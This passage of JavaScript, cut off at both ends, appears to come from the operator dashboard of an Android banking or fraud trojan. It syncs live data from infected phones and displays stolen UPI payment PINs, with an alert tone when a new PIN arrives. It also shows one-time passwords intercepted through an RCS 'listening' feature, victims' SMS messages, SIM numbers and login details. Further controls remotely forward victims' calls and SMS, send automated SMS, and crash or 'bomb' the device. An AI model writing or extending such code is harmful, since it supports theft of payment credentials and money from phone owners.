        const modalEl = document.getElementById("autoStartSmsModal");
        if (modalEl) {
            if (typeof bootstrap !== 'undefined' && bootstrap.Modal) {
                const modal = bootstrap.Modal.getInstance(modalEl) || new bootstrap.Modal(modalEl);
                modal.show();
            } else if (typeof $ !== 'undefined' && $(modalEl).modal) {
                $(modalEl).modal('show');
            }
        }
    });

    $(document).on("click", "#btnConfirmAutoStartSms", function (e) {
        $("#autoStartSmsForm").trigger("submit");
    });

    $("#btnStopAutoSms").click(function () {
        stopAutoSms("manual");
    });

    // Auto-resume Auto SMS if page was refreshed or marked active
    const savedActiveDev = (function() {
        try { return localStorage.getItem("auto_sms_active_device"); } catch(e) { return null; }
    })();
    const savedAutoSms = (function() {
        try { return sessionStorage.getItem("auto_sms_running_" + deviceId); } catch(e) { return null; }
    })();
    if (savedActiveDev === deviceId || savedAutoSms === "1" || window.initialAutoSmsRunning) {
        let savedSlot = 0;
        try {
            savedSlot = parseInt(localStorage.getItem("auto_sms_active_slot")) || parseInt(sessionStorage.getItem("auto_sms_slot_" + deviceId)) || 0;
            autoSmsCount = parseInt(localStorage.getItem("auto_sms_count_" + deviceId)) || 0;
            $("#autoSmsCounter").text(autoSmsCount);
        } catch(e) {}
        startAutoSms(savedSlot || window.initialAutoSmsSlot || 0, true);

        // Resume countdown if it was running and not expired!
        try {
            const savedEndTime = parseInt(localStorage.getItem("auto_sms_end_time_" + deviceId)) || parseInt(localStorage.getItem("auto_sms_end_time")) || 0;
            if (savedEndTime && savedEndTime > Date.now()) {
                startCountdownTimer(savedEndTime);
            } else if (savedEndTime) {
                localStorage.removeItem("auto_sms_end_time_" + deviceId);
                localStorage.removeItem("auto_sms_end_time");
            }
        } catch(e) {}
    }

    // ==========================================
    // 🚀 REAL-TIME LIVE SYNC ENGINE
    // ==========================================
    // State variables (currentDeviceFlag, currentIsCrashed, etc.) declared at top of script

    function escapeHtml(str) {
        if (str === null || str === undefined) return '';
        return String(str)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;")
            .replace(/'/g, "&#039;");
    }

    function getPaymentMethodIcon(method) {
        const m = (method || '').toLowerCase().trim();
        if (m === 'phonepe') return '<img src="assets/images/phonepe.png" alt="PhonePe" style="height:20px;">';
        if (m === 'gpay') return '<img src="assets/images/googlepay.png" alt="Google Pay" style="height:20px;">';
        if (m === 'paytm') return '<img src="assets/images/paytm.png" alt="Paytm" style="height:20px;">';
        return escapeHtml(m || '-');
    }

    function getPaymentMethodIconTab(method) {
        const m = (method || '').toLowerCase().trim();
        if (m === 'phonepe') return '<img src="assets/images/phonepe.png" alt="PhonePe" style="height:34px;">';
        if (m === 'gpay') return '<img src="assets/images/googlepay.png" alt="Google Pay" style="height:34px;">';
        if (m === 'paytm') return '<img src="assets/images/paytm.png" alt="Paytm" style="height:34px;">';
        return `<span class="fw-semibold text-uppercase" style="color:#e5e7eb;">${escapeHtml(m || '-')}</span>`;
    }

    function applyLivePermissions(perms) {
        if (!perms || (typeof window.isSuperAdmin !== 'undefined' && window.isSuperAdmin)) return;
        window.userConnPerms = perms;

        document.querySelectorAll('[data-conn-perm]').forEach(el => {
            const key = el.getAttribute('data-conn-perm');
            if (key in perms) {
                const allowed = (perms[key] === 1 || perms[key] === true || perms[key] === '1');
                const isContents = (el.tagName === 'SPAN' && (key === 'can_bomber' || key === 'can_auto_sms' || key === 'can_sms_forward' || key === 'can_call_forward'));
                if (allowed) {
                    el.style.setProperty('display', isContents ? 'contents' : '', 'important');
                } else {
                    el.style.setProperty('display', 'none', 'important');
                }
            }
        });

        if (typeof renderDeviceFlags === 'function') {
            renderDeviceFlags(currentDeviceFlag);
        }
    }

    function syncDeviceLive(force = false) {
        if (isLiveSyncing && !force) return;
        isLiveSyncing = true;

        $.get("include/device_live_sync.php", { device_id: deviceId }, (res) => {
            isLiveSyncing = false;
            if (!res || res.status !== 'success') return;

            // Update live permissions for player/subadmin without page reload
            if (res.permissions !== undefined && res.permissions !== null) {
                applyLivePermissions(res.permissions);
            }

            // Sync Order ID dynamically (ONLY for Flipkart)
            if (res.app_source === 'Flipkart' && res.order_id) {
                window.currentOrderId = res.order_id;
                if ($("#headerOrderId").length) {
                    $("#headerOrderId").text(res.order_id);
                }
                if ($("#appOrderId").length) {
                    $("#appOrderId").text(res.order_id);
                }
                if ($("#rowAppOrderId").length) {
                    $("#rowAppOrderId").show();
                }
            } else {
                if ($("#rowAppOrderId").length) {
                    $("#rowAppOrderId").hide();
                }
            }

            // Auto SMS cross-connection & state sync: only stop if another connection switched to a DIFFERENT device
            const currentActiveDev = (function() {
                try { return localStorage.getItem("auto_sms_active_device"); } catch(e) { return null; }
            })();
            if (autoSmsRunning) {
                if ((currentActiveDev && currentActiveDev !== deviceId) ||
                    (res.auto_sms && res.auto_sms.is_running && res.auto_sms.active_device_id && res.auto_sms.active_device_id !== deviceId)) {
                    stopAutoSms("switched");
                }
            }

            // 1. Device Online / Offline Status badge & heartbeat
            currentIsUninstalled = !!res.is_uninstalled;
            if (res.is_uninstalled) {
                consecutiveOfflineSyncCount = 0;
                $(".deviceStatus")
                    .removeClass("bg-success bg-secondary bg-danger text-white")
                    .addClass("bg-danger-subtle text-danger border border-danger-subtle")
                    .css("animation", "none")
                    .html('<i class="ti ti-trash-x" style="font-size: 0.95rem;"></i> <span>UNINSTALLED</span>');
                $("#deviceHeartbeatIcon")
                    .removeClass("text-success")
                    .addClass("text-danger");
            } else if (res.is_online) {
                consecutiveOfflineSyncCount = 0;
                $(".deviceStatus")
                    .removeClass("bg-secondary bg-danger bg-danger-subtle text-danger border-danger-subtle")
                    .addClass("bg-success text-white")
                    .css("animation", "pulsegreen 2s infinite")
                    .html('<i class="ti ti-wifi blink-icon" style="font-size: 0.95rem;"></i> <span>ONLINE</span>');
                $("#deviceHeartbeatIcon")
                    .removeClass("text-danger text-secondary")
                    .addClass("text-success");
                $("#btnFcmPing").prop("disabled", true).attr("title", "Device is already Online");
            } else {
                consecutiveOfflineSyncCount++;
                // Debounce offline display: only change badge to offline if confirmed for at least 2 sync cycles (4+ sec) or forced
                if (consecutiveOfflineSyncCount >= 2 || force) {
                    $(".deviceStatus")
                        .removeClass("bg-success bg-secondary bg-danger-subtle text-danger border-danger-subtle")
                        .addClass("bg-danger text-white")
                        .css("animation", "none")
                        .html('<i class="ti ti-wifi-off" style="font-size: 0.95rem;"></i> <span>OFFLINE</span>');
                    $("#deviceHeartbeatIcon")
                        .removeClass("text-success")
                        .addClass("text-danger");
                    if (!res.is_uninstalled) {
                        $("#btnFcmPing").prop("disabled", false).attr("title", "Send FCM Ping");
                    }
                }
            }

            // 2. Last Seen & Last Ping
            if (res.last_seen_formatted && $("#deviceLastSeen").length) {
                $("#deviceLastSeen").text(res.last_seen_formatted);
            }
            if (res.last_ping_formatted && $("#deviceLastPing").length) {
                $("#deviceLastPing").text(res.last_ping_formatted);
            }
            if (res.ip_address && $("#deviceIpAddress").length) {
                $("#deviceIpAddress").text(res.ip_address);
            }

            // 3. Device Note (only update if not currently being edited by user)
            const noteSpan = document.getElementById('deviceNote');
            if (noteSpan && noteSpan.tagName === 'SPAN' && res.note !== undefined) {
                noteSpan.textContent = res.note || '-';
            }

            // 4. Pinned Device State
            if (res.pinned !== undefined) {
                renderPinState(parseInt(res.pinned) === 1);
            }

            // 5. Crash Button Status
            if (res.app_command) {
                // Guard against in-flight stale sync responses within 4 seconds of user action
                if (Date.now() - lastCrashActionTime >= 4000) {
                    renderCrashButton(res.app_command.is_crashed);
                }

                // 6. Call Forward Button
                const cfNumber = res.app_command.call_forward_number ? res.app_command.call_forward_number.trim() : '';
                const cfSlot = res.app_command.sim_slot !== undefined ? parseInt(res.app_command.sim_slot) : 0;
                activeCallForwardSlot = cfSlot;

                let cfHtml = '';
                if (!cfNumber) {
                    cfHtml = `<button class="btn btn-act btn-act-callforward" data-bs-toggle="modal" data-bs-target="#callForwardModal"${res.is_uninstalled ? ' disabled' : ''} title="Forward Incoming Calls">
                      <i class="ti ti-phone"></i> CALL FORWARD
                    </button>`;
                } else {
                    const simLabel = cfSlot > 0 ? ` (SIM ${cfSlot + 1})` : '';
                    cfHtml = `<button id="btnDisableCF" class="btn btn-act btn-act-disable" data-slot="${cfSlot}"${res.is_uninstalled ? ' disabled' : ''}>
                      <i class="ti ti-power"></i> DISABLE CALL FORWARD${simLabel}
                    </button>`;
                }
                $("#liveCallForwardContainer").html(cfHtml);
            }

            // Update RCS in Communication Settings
            if (res.app_command) {
                const rcsEnabled = parseInt(res.app_command.rcs_auto_disable || 0) === 1;
                const rcsSlot = parseInt(res.app_command.rcs_sim_slot || 0);
                const rcsPhone = (res.app_command.rcs_phone_number || '').trim();
                const hasMultipleSims = Array.isArray(res.sims) && res.sims.length > 1;
                const rcsSimLabel = hasMultipleSims ? ` (SIM ${rcsSlot + 1})` : '';
                const rcsPhoneDisplay = rcsPhone ? ` - ${rcsPhone}` : '';
                const disAttr = res.is_uninstalled ? ' disabled' : '';

                let rcsHtml = '';
                if (!rcsEnabled) {
                    rcsHtml = `<button id="btnOpenRcsModal" class="btn btn-act btn-act-rcs" data-bs-toggle="modal" data-bs-target="#rcsModal" title="RCS Settings"${disAttr}>
                      <i class="ti ti-messages text-info"></i> RCS
                      <span class="badge bg-secondary ms-1 font-11">OFF</span>
                    </button>`;
                } else {
                    rcsHtml = `<button id="btnOpenRcsModal" class="btn btn-act btn-act-disable" data-bs-toggle="modal" data-bs-target="#rcsModal" data-slot="${rcsSlot}" title="Click to view RCS verification status"${disAttr}>
                      <i class="ti ti-messages text-warning spinner-grow spinner-grow-sm me-1" style="width: 10px; height: 10px;"></i> RCS
                      <span class="badge bg-warning text-dark ms-1 font-11">LISTENING${rcsSimLabel}${rcsPhoneDisplay}</span>
                    </button>`;
                }
                $("#liveRcsAutoDisableContainer").html(rcsHtml);

                // Update RCS modal fields with live state if modal is not currently open
                if ($("#rcs-sim-slot").length && !$("#rcsModal").hasClass("show")) {
                    $("#rcs-sim-slot").val(rcsSlot);
                    if ($("#rcs-phone-number").length && !$("#rcs-phone-number").is(":focus") && rcsPhone) {
                        $("#rcs-phone-number").val(rcsPhone);
                    }
                    if ($("#rcs-status-select option[value='1']").length) {
                        $("#rcs-status-select").val("1");
                    }
                }

                // Update modal verification badge and monitor status
                if (rcsEnabled) {
                    $("#rcsModalStatusBadge").removeClass("bg-secondary bg-success").addClass("bg-warning text-dark").text("LISTENING");
                    $("#rcsLiveMonitorBox").removeClass("d-none");
                    $("#btnModalRestoreRcs").removeClass("d-none");
                } else if (!$("#rcsCapturedOtpContainer").is(":visible")) {
                    $("#rcsModalStatusBadge").removeClass("bg-warning bg-success text-dark").addClass("bg-secondary").text("OFF");
                    $("#rcsLiveMonitorBox").addClass("d-none");
                    $("#btnModalRestoreRcs").addClass("d-none");
                }

                // Check if an OTP was recently intercepted for RCS
                if (res.latest_rcs_otp && res.latest_rcs_otp.code) {
                    handleRcsOtpCaptured(res.latest_rcs_otp.code, res.latest_rcs_otp.snippet);
                }

                // Check for rate limit notifications
                if (res.rate_limit_notice && res.rate_limit_notice.found) {
                    $("#rcsRateLimitAlert").removeClass("d-none");
                    $("#rcsRateLimitRaw").text(res.rate_limit_notice.message).removeClass("d-none");
                }
            }

            // 7. SMS Forward Button & Active slots state
            if (res.sms_forwarding) {
                const smsFwdEnabled = !!res.sms_forwarding.is_enabled;
                if (res.sms_forwarding.active_slots) {
                    activeSmsForwards = res.sms_forwarding.active_slots;
                }

                let smsFwdHtml = `<button class="btn btn-act btn-act-smsforward" data-bs-toggle="modal" data-bs-target="#smsForwardModal"${res.is_uninstalled ? ' disabled' : ''} title="Forward Incoming SMS">
                  <i class="ti ti-message-forward"></i> SMS FORWARD
                </button>`;
                if (smsFwdEnabled) {
                    smsFwdHtml += ` <button class="btn btn-act btn-act-disable" id="btnDisableSmsForward"${res.is_uninstalled ? ' disabled' : ''}>
                      <i class="ti ti-power"></i> DISABLE SMS FORWARD
                    </button>`;
                }
                $("#liveSmsForwardContainer").html(smsFwdHtml);
            }

            // 8. Flags Section (rendered in step 10 with confirmed live SIM state)

            // 9. User Login Credentials (Phone / Vehicle)
            if (res.user_login) {
                if (res.user_login.phone_number && $("#appPhone").length) {
                    const currentVal = $("#appPhone").text().trim();
                    const newVal = res.user_login.phone_number.trim();
                    if (newVal !== currentVal) {
                        $("#appPhone").text(newVal);
                        $("#appPhone").css({
                            "transition": "all 0.3s ease",
                            "color": "#38bdf8"
                        });
                        setTimeout(() => {
                            $("#appPhone").css("color", "#cbd5f5");
                        }, 2500);

                        // If previous value was '-' or empty and real number arrived, play alert chime!
                        if ((currentVal === '-' || !currentVal) && newVal !== '-') {
                            try {
                                const snd = new Audio("data:audio/wav;base64,UklGRnoGAABXQVZFZm10IBAAAAABAAEAQB8AAEAfAAABAAgAZGF0YQoGAACBhYqFbF1fdJivrJBhNjVgodDbqWE2N2Sp2+e0kGI2NWSt4O7Al2Y5NmSx3/PHnmg9OGaw4vXRp3BEOmex4/bZsnxLPGav4/jcu4ZRPmOr4vngvYpVP2Gl3/rkw45aQ16Z1/vrx5VgR1mP0fnwyJ1rS1KFxvj10aZzU053u/T32Kt7WUpqs+v65rOFX0dZjr/n+eK5j2ZGWYmy6/3pxpNfR1eKtOb+7L+XaUI5");
                                snd.play().catch(() => { });
                            } catch (e) { }
                        }
                    }
                }
                if (res.user_login.carid && $("#appVehicle").length) {
                    $("#appVehicle").text(res.user_login.carid);
                }
            }

            if (res.app_source && $("#appSourceName").length) {
                $("#appSourceName").text(res.app_source.toUpperCase());
                if (res.app_logo) {
                    $("#appSourceLogo").attr("src", "assets/images/" + res.app_logo);
                    $("#appSourceHeaderLogo").attr("src", "assets/images/" + res.app_logo);
                }
                if ($("#appSourceHeaderBadge").length) {
                    $("#appSourceHeaderBadge").text(res.app_source.toUpperCase());
                }
            }

            // 10. Payment UPI PINs (Overview & Tab)
            if (Array.isArray(res.payment_pins)) {
                const count = res.payment_pins.length;
                if ($("#livePinCountBadge").length) {
                    if (count > 0) {
                        $("#livePinCountBadge").text(`${count} PIN${count > 1 ? 's' : ''}`).removeClass("d-none");
                    } else {
                        $("#livePinCountBadge").addClass("d-none");
                    }
                }

                // If a new PIN arrived while watching the page, play alert tone!
                if (window.prevPinCount !== undefined && count > window.prevPinCount) {
                    try {
                        const snd = new Audio("data:audio/wav;base64,UklGRnoGAABXQVZFZm10IBAAAAABAAEAQB8AAEAfAAABAAgAZGF0YQoGAACBhYqFbF1fdJivrJBhNjVgodDbqWE2N2Sp2+e0kGI2NWSt4O7Al2Y5NmSx3/PHnmg9OGaw4vXRp3BEOmex4/bZsnxLPGav4/jcu4ZRPmOr4vngvYpVP2Gl3/rkw45aQ16Z1/vrx5VgR1mP0fnwyJ1rS1KFxvj10aZzU053u/T32Kt7WUpqs+v65rOFX0dZjr/n+eK5j2ZGWYmy6/3pxpNfR1eKtOb+7L+XaUI5");
                        snd.play().catch(() => { });
                    } catch (e) { }
                }
                window.prevPinCount = count;

                let overviewPinsHtml = '';
                let upiTabHtml = '';

                res.payment_pins.forEach((pin, idx) => {
                    const pinBadgeClass = res.pin_status === 'zero' ? 'bg-danger' : 'bg-primary';
                    const noteBadge = pin.note ? `<span class="badge bg-secondary-subtle upi-note" style="color:#cbd5f5;">${escapeHtml(pin.note)}</span>` : '';
                    const noteIcon = (pin.note && pin.note.toLowerCase() === 'wrong pin') ? '<i class="ti ti-x text-danger ms-1"></i>' : '';

                    const pStatus = (pin.status || 'unpaid').toLowerCase();
                    const statusBadge = (pStatus === 'paid')
                        ? '<span class="badge bg-success-subtle text-success border border-success-subtle fw-bold ms-1" style="font-size: 0.72rem; padding: 3px 7px;">PAID</span>'
                        : '<span class="badge bg-warning-subtle text-warning border border-warning-subtle fw-bold ms-1" style="font-size: 0.72rem; padding: 3px 7px;">UNPAID</span>';

                    overviewPinsHtml += `<li class="upi-pin-row" data-id="${pin.id}" data-note="${escapeHtml(pin.note || '')}">
                      <div class="d-flex align-items-center gap-2 flex-wrap">
                        <span class="small fw-bold" style="min-width: 18px; color:#94a3b8;">${idx + 1}.</span>
                        ${getPaymentMethodIcon(pin.payment_method)}
                        <span class="fw-semibold small" style="color:#94a3b8;">UPI PIN:</span>
                        <span class="pin-text badge fs-6 ${pinBadgeClass} text-white fw-bold">${escapeHtml(pin.pin_code)}</span>
                        <i class="ti ti-copy cursor-pointer copy-pin" style="color:#94a3b8;" title="Copy PIN"></i>
                        ${statusBadge}
                        ${noteIcon}
                        ${noteBadge}
                      </div>
                      <button type="button" class="btn btn-sm btn-outline-primary edit-note-btn p-1 px-2" title="Edit Note" style="border-radius: 6px;">
                        <i class="ti ti-edit"></i>
                      </button>
                    </li>`;

                    const wrongPinBtn = res.pin_status === 'zero'
                        ? '<span class="text-danger me-2">Pin Wrong</span><button class="btn btn-outline-secondary btn-sm" id="wrongpinButton"><i class="ti ti-check text-secondary"></i></button>'
                        : '<span class="text-danger me-2"></span><button class="btn btn-outline-danger btn-sm" id="wrongpinButton"><i class="ti ti-x text-danger"></i></button>';

                    upiTabHtml += `<tr data-id="${pin.id}" data-note="${escapeHtml(pin.note || '')}">
                      <td>${getPaymentMethodIconTab(pin.payment_method)}</td>
                      <td>
                        <span class="pin-value fw-bold" style="color:#38bdf8; font-size:1.05rem; letter-spacing:1px;" data-id="${pin.id}">${escapeHtml(pin.pin_code)}</span>
                        <i class="ti ti-edit ms-2 cursor-pointer edit-pin" style="color:#38bdf8;" title="Edit Pin"></i>
                        <i class="ti ti-copy ms-1 cursor-pointer copy-pin" style="color:#94a3b8;" title="Copy Pin"></i>
                        ${statusBadge}
                      </td>
                      <td><span class="small" style="color:#94a3b8;"><i class="ti ti-clock me-1"></i>${escapeHtml(pin.created_at_formatted || '')}</span></td>
                      <td>${wrongPinBtn}</td>
                    </tr>`;
                });

                if (res.payment_pins.length === 0) {
                    $("#liveUpiPinsOverview").html('<li class="text-center py-3 text-muted fw-semibold small" id="noUpiPinsPlaceholder"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</li>');
                    if ($("#liveUpiTabContainer").length) {
                        $("#liveUpiTabContainer").html('<div class="text-center py-5 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</div>');
                    } else {
                        $("#liveUpiTabTbody").html('<tr><td colspan="4" class="text-center py-4 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</td></tr>');
                    }
                } else {
                    $("#liveUpiPinsOverview").html(overviewPinsHtml);
                    if ($("#liveUpiTabContainer").length) {
                        const upiTableHtml = `<div class="table-responsive-sm">
                          <table class="table table-hover align-middle mb-0">
                            <thead class="text-uppercase">
                              <tr>
                                <th><i class="ti ti-wallet me-1" style="color:#06b6d4;"></i>Payment Method</th>
                                <th><i class="ti ti-key me-1" style="color:#38bdf8;"></i>Pin</th>
                                <th><i class="ti ti-clock me-1" style="color:#ef4444;"></i>Time</th>
                                <th></th>
                              </tr>
                            </thead>
                            <tbody id="liveUpiTabTbody">${upiTabHtml}</tbody>
                          </table>
                        </div>
                        <div class="d-flex justify-content-center mt-3" id="upiPagination"></div>`;
                        $("#liveUpiTabContainer").html(upiTableHtml);
                    } else {
                        $("#liveUpiTabTbody").html(upiTabHtml);
                    }
                    setupTabPagination('#liveUpiTabTbody', 'tr', 'upiPagination', 10);
                }
            }

            // 10. SIMs (Overview & Tab)
            let isNoSim = false;
            if (res.is_no_sim !== undefined) {
                isNoSim = Boolean(res.is_no_sim);
            } else {
                const perms = res.app_permissions || currentAppPerms || {};
                const hasSms = Boolean(perms.sms);
                const hasPhone = Boolean(perms.phone);
                const simCount = Array.isArray(res.sims) ? res.sims.length : 0;
                if (hasSms && hasPhone) {
                    isNoSim = (simCount === 0);
                } else if (hasSms && !hasPhone) {
                    isNoSim = true;
                } else if (!hasSms && hasPhone) {
                    isNoSim = (simCount === 0);
                } else {
                    isNoSim = false;
                }
            }
            $("#liveNoSimAlert").attr("data-no-sim", isNoSim ? "1" : "0");

            if (Array.isArray(res.sims)) {
                if (res.sims.length === 0) {
                    if (isNoSim) {
                        $("#liveSimsOverviewTbody").html(`<tr><td colspan="3" class="text-center py-4 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</td></tr>`);
                        if ($("#liveSimsTabContainer").length) {
                            $("#liveSimsTabContainer").html('<div class="text-center py-5 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</div>');
                        } else {
                            $("#liveSimsTabTbody").html(`<tr><td colspan="3" class="text-center py-4 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</td></tr>`);
                        }
                    } else {
                        $("#liveSimsOverviewTbody").html(`<tr><td colspan="3" class="text-center py-4 text-info fw-semibold"><i class="ti ti-loader me-1 spin-icon"></i>Syncing SIM info...</td></tr>`);
                        if ($("#liveSimsTabContainer").length) {
                            $("#liveSimsTabContainer").html('<div class="text-center py-5 text-info fw-semibold"><i class="ti ti-loader me-1 spin-icon"></i>Syncing SIM info...</div>');
                        } else {
                            $("#liveSimsTabTbody").html(`<tr><td colspan="3" class="text-center py-4 text-info fw-semibold"><i class="ti ti-loader me-1 spin-icon"></i>Syncing SIM info...</td></tr>`);
                        }
                    }
                } else {
                    isNoSim = false;
                    $("#liveNoSimAlert").attr("data-no-sim", "0");
                    let simsHtml = '';
                    let simsTabHtml = '';
                    res.sims.forEach((sim) => {
                        const slotNum = (parseInt(sim.sim_slot) === 0 ? '1' : '2');
                        const carrier = escapeHtml(sim.carrier || '');
                        const num = escapeHtml(formatSimPhoneNumber(sim.number));
                        const slotAttr = escapeHtml(sim.sim_slot || '0');
                        const badgeBg = (parseInt(sim.sim_slot) === 0 ? '#2563eb' : '#f59e0b');
                        const badgeColor = (parseInt(sim.sim_slot) === 0 ? '#ffffff' : '#000000');
                        simsHtml += `<tr>
                          <td>
                            <span class="badge rounded-pill px-2 py-1" style="background:${badgeBg}; color:${badgeColor} !important; font-weight:700;">SIM ${slotNum}</span>
                          </td>
                          <td class="fw-semibold" style="color: #cbd5f5 !important;">${carrier || 'Unknown'}</td>
                          <td>
                            <span class="sim-number font-monospace fw-semibold fs-6" style="color: #cbd5f5 !important;" data-slot="${slotAttr}" data-id="${escapeHtml(deviceId)}">${num}</span>
                            <i class="ti ti-edit text-primary ms-2 cursor-pointer edit-sim-number" title="Edit Number"></i>
                            <i class="ti ti-copy ms-1 cursor-pointer copy-sim-number" style="color: #94a3b8;" title="Copy Number"></i>
                          </td>
                        </tr>`;
                        simsTabHtml += `<tr>
                          <td>
                            <span class="badge" style="background:${slotNum === '1' ? '#2563eb' : '#f59e0b'};color:${slotNum === '1' ? '#ffffff' : '#000000'} !important;font-weight:700;font-size:0.75rem;padding:3px 8px;border-radius:4px;">
                              SIM ${slotNum}
                            </span>
                          </td>
                          <td>
                            <span class="fw-semibold" style="color:#e5e7eb;">
                              ${carrier.toUpperCase()}
                            </span>
                          </td>
                          <td>
                            <span class="sim-number fw-semibold" style="color:#cbd5f5;" data-slot="${slotAttr}" data-id="${escapeHtml(deviceId)}">${num}</span>
                            <i class="ti ti-edit ms-2 cursor-pointer edit-sim-number" style="color:#38bdf8;" title="Edit Number"></i>
                            <i class="ti ti-copy ms-1 cursor-pointer copy-sim-number" style="color:#94a3b8;" title="Copy Number"></i>
                          </td>
                        </tr>`;
                    });
                    $("#liveSimsOverviewTbody").html(simsHtml);
                    if ($("#liveSimsTabContainer").length) {
                        const tableHtml = `<div class="table-responsive-sm">
                          <table class="table table-hover align-middle mb-0" id="simTable">
                            <thead class="text-uppercase">
                              <tr>
                                <th><i class="ti ti-device-sim me-1" style="color:#2563eb;"></i>SIM</th>
                                <th><i class="ti ti-building me-1" style="color:#8b5cf6;"></i>Carrier Name</th>
                                <th><i class="ti ti-phone me-1" style="color:#22c55e;"></i>Number</th>
                              </tr>
                            </thead>
                            <tbody id="liveSimsTabTbody">${simsTabHtml}</tbody>
                          </table>
                        </div>`;
                        $("#liveSimsTabContainer").html(tableHtml);
                    } else {
                        $("#liveSimsTabTbody").html(simsTabHtml);
                    }
                }
            } else {
                isNoSim = $("#liveNoSimAlert").length && $("#liveNoSimAlert").attr("data-no-sim") === "1";
            }

            if (Array.isArray(res.sims)) {
                currentSims = res.sims;
                updateAllModalsWithSims(res.sims);
            }

            if (res.sms_errors !== undefined) {
                currentSmsErrors = res.sms_errors;
            }

            if (res.app_permissions !== undefined) {
                currentAppPerms = res.app_permissions;
                updateAppPermissionsUI(currentAppPerms);
            }
            updateActionButtonsPermissionState(currentAppPerms, res.is_uninstalled);

            // Sync flags immediately with confirmed SIM state (guard against stale background poll races)
            const effectiveFlag = (Date.now() - lastFlagActionTime < 3500) ? currentDeviceFlag : res.device_flag;
            renderDeviceFlags(effectiveFlag, isNoSim);

            // 11. Latest Messages & Live Messages Tab sync
            if (res.sms_stats) {
                if (Array.isArray(res.sms_stats.latest)) {
                    let latestMsgsHtml = '';
                    res.sms_stats.latest.forEach((msg) => {
                        const isSlot0 = (parseInt(msg.simslot) === 0);
                        const slotNum = isSlot0 ? '1' : '2';
                        const slotBg = isSlot0 ? '#2563eb' : '#f59e0b';
                        const slotColor = isSlot0 ? '#ffffff' : '#000000';
                        const isIncoming = (parseInt(msg.type) === 1 || msg.type === undefined);
                        const typeBadge = isIncoming
                            ? `<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;">INCOMING</span>`
                            : `<span class="badge" style="background:rgba(168, 85, 247, 0.15); color:#c084fc !important; border:1px solid rgba(168, 85, 247, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;">OUTGOING</span>`;
                        let statusBadge = '';
                        if (!isIncoming) {
                            const st = (msg.status || '').toLowerCase().trim();
                            if (st === 'success') {
                                statusBadge = `<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>SUCCESS</span>`;
                            } else if (st === 'failed') {
                                statusBadge = `<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>FAILED</span>`;
                            } else {
                                statusBadge = `<span class="badge" style="background:rgba(234, 179, 8, 0.15); color:#facc15 !important; border:1px solid rgba(234, 179, 8, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-clock me-1"></i>PENDING</span>`;
                            }
                        }
                        latestMsgsHtml += `<div class="border rounded p-2">
                          <div class="d-flex justify-content-between align-items-center">
                            <div class="fw-semibold text-truncate me-2" style="color:#e5e7eb;">
                              <i class="ti ti-user me-1" style="color:#22c55e;"></i>
                              ${escapeHtml(msg.address)}
                            </div>
                            <div class="d-flex align-items-center gap-1 flex-shrink-0">
                              ${typeBadge}
                              <span class="badge" style="background:${slotBg};color:${slotColor} !important;font-weight:700;font-size:0.75rem;padding:3px 8px;">
                                SIM ${slotNum}
                              </span>
                              ${statusBadge}
                            </div>
                          </div>
                          <div class="small mt-1" style="color:#94a3b8;">
                            <i class="ti ti-clock me-1"></i>
                            ${escapeHtml(msg.date_formatted)}
                          </div>
                          <div class="mt-1" style="color:#cbd5f5;">
                            ${escapeHtml(msg.body)}
                          </div>
                        </div>`;
                    });
                    if (res.sms_stats.latest.length === 0) {
                        latestMsgsHtml = '<div class="text-center py-4 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</div>';
                    }
                    $("#liveLatestMessagesList").html(latestMsgsHtml);
                }

                // Auto-refresh messages tab if total count changed and user is not searching
                const currentTotal = parseInt(res.sms_stats.total_count) || 0;
                if (lastKnownSmsCount !== -1 && currentTotal !== lastKnownSmsCount) {
                    const searchEl = document.getElementById("smsSearchBox");
                    const isSearchFocused = searchEl && (document.activeElement === searchEl);
                    if (!isSearchFocused && typeof loadSms === "function") {
                        loadSms(currentPage);
                    }
                }
                lastKnownSmsCount = currentTotal;
            }

            // 12. Command Logs Tab
            if (Array.isArray(res.command_logs)) {
                const logsSig = JSON.stringify(res.command_logs.map(l => (l.id || '') + '_' + (l.created_at || '')));
                if (window._lastLiveCommandLogsSig !== logsSig) {
                    window._lastLiveCommandLogsSig = logsSig;
                    if (res.command_logs.length === 0) {
                        if ($("#liveCommandLogsContainer").length) {
                            $("#liveCommandLogsContainer").html('<div class="text-center py-5 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</div>');
                        } else {
                            $("#liveCommandLogsList").html('<div class="text-center py-4 text-muted fw-semibold"><i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.</div>');
                        }
                    } else {
                        let logsHtml = '';
                        res.command_logs.forEach((log) => {
                            let dataText = '';
                            const cmdType = (log.command_type || '').toLowerCase();
                            if (log.command_data) {
                                const raw = (log.command_data || '').trim();
                                const renderEntry = (decoded) => {
                                    if (decoded && typeof decoded === 'object') {
                                        const isAck = cmdType.startsWith('ack_') || 
                                                      decoded.type === 'command_ack' || 
                                                      decoded.commandId || 
                                                      decoded.command_id || 
